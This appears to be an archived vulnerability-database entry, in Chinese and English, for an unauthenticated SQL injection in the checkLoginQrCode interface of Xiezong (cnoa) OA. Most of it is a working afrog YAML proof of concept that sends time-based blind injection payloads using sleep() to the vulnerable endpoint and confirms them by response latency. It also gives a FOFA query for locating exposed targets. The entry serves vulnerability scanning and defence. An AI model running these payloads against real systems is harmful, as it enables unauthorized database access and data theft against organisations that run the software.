---
title: 'cnoa-checkLoginQrCode-sqli: 协众 OA checkLoginQrCode SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: cnoa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cnoa-checkLoginQrCode-sqli.yaml
biupoc_url: https://poc.biu.life/ti/aBt7mOFkvxjyO0YmcQkZ66UzJcrNib2_K2Yb0Cyk0AVP4YSZ22qaYgMV1ZmGgg_xNQZ7TsOcJgR2xdkVpBOK13inuR7Ly2L1F-qTBUBj
references:
- https://github.com/hackoadmin/POC2/blob/main/%E5%8D%8F%E4%BC%97OA/%E5%8D%8F%E4%BC%97OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3checkLoginQrCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://www.ddpoc.com/DVB-2024-8585.html
- https://cn-sec.com/archives/tag/checkloginqrcode
- https://www.tutusec.com/1136.html
- http://download.csdn.net/blog/column/12845133/144455607
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E5%8D%8F%E4%BC%97OA/%E5%8D%8F%E4%BC%97OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3checkLoginQrCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://blog.csdn.net/2202_75337448/article/details/144733516
---

# cnoa-checkLoginQrCode-sqli: 协众 OA checkLoginQrCode SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aBt7mOFkvxjyO0YmcQkZ66UzJcrNib2_K2Yb0Cyk0AVP4YSZ22qaYgMV1ZmGgg_xNQZ7TsOcJgR2xdkVpBOK13inuR7Ly2L1F-qTBUBj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cnoa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Xiezong OA system has a SQL injection vulnerability in the checkLoginQrCode interface.Unauthenticated attackers can exploit this vulnerability to extract information from the database.fofa: app="协众软件-协众OA"

## PoC

```yaml
id: cnoa-checkLoginQrCode-sqli
info:
  name: 协众 OA checkLoginQrCode SQL Injection
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Xiezong OA system has a SQL injection vulnerability in the checkLoginQrCode interface.
    Unauthenticated attackers can exploit this vulnerability to extract information from the database.
    fofa: app="协众软件-协众OA"
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%8D%8F%E4%BC%97OA/%E5%8D%8F%E4%BC%97OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3checkLoginQrCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
  tags: cnoa,sqli
  created: 2024/12/31

rules:
  r0:
    request:
      method: POST
      path: /index.php?app=main&func=common&action=commonJob&act=checkLoginQrCode
      body: id=(select * from (select sleep(10))z)
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"failure":true') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r1:
    request:
      method: POST
      path: /index.php?app=main&func=common&action=commonJob&act=checkLoginQrCode
      body: id=(select * from (select sleep(6))z)
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"failure":true') &&
      response.latency <= 8000 &&  
      response.latency >= 6000
  r2:
    request:
      method: POST
      path: /index.php?app=main&func=common&action=commonJob&act=checkLoginQrCode
      body: id=(select * from (select sleep(10))z)
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"failure":true') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r3:
    request:
      method: POST
      path: /index.php?app=main&func=common&action=commonJob&act=checkLoginQrCode
      body: id=(select * from (select sleep(6))z)
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"failure":true') &&
      response.latency <= 8000 &&  
      response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_cnoa-checkloginqrcode-sqli-协众-oa-checkloginqrcode-sql-injection.yaml`](../../pocs/2025/2025_cnoa-checkloginqrcode-sqli-协众-oa-checkloginqrcode-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cnoa-checkLoginQrCode-sqli.yaml
- https://github.com/hackoadmin/POC2/blob/main/%E5%8D%8F%E4%BC%97OA/%E5%8D%8F%E4%BC%97OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3checkLoginQrCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://www.ddpoc.com/DVB-2024-8585.html
- https://cn-sec.com/archives/tag/checkloginqrcode
- https://www.tutusec.com/1136.html
- http://download.csdn.net/blog/column/12845133/144455607
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E5%8D%8F%E4%BC%97OA/%E5%8D%8F%E4%BC%97OA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3checkLoginQrCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://blog.csdn.net/2202_75337448/article/details/144733516
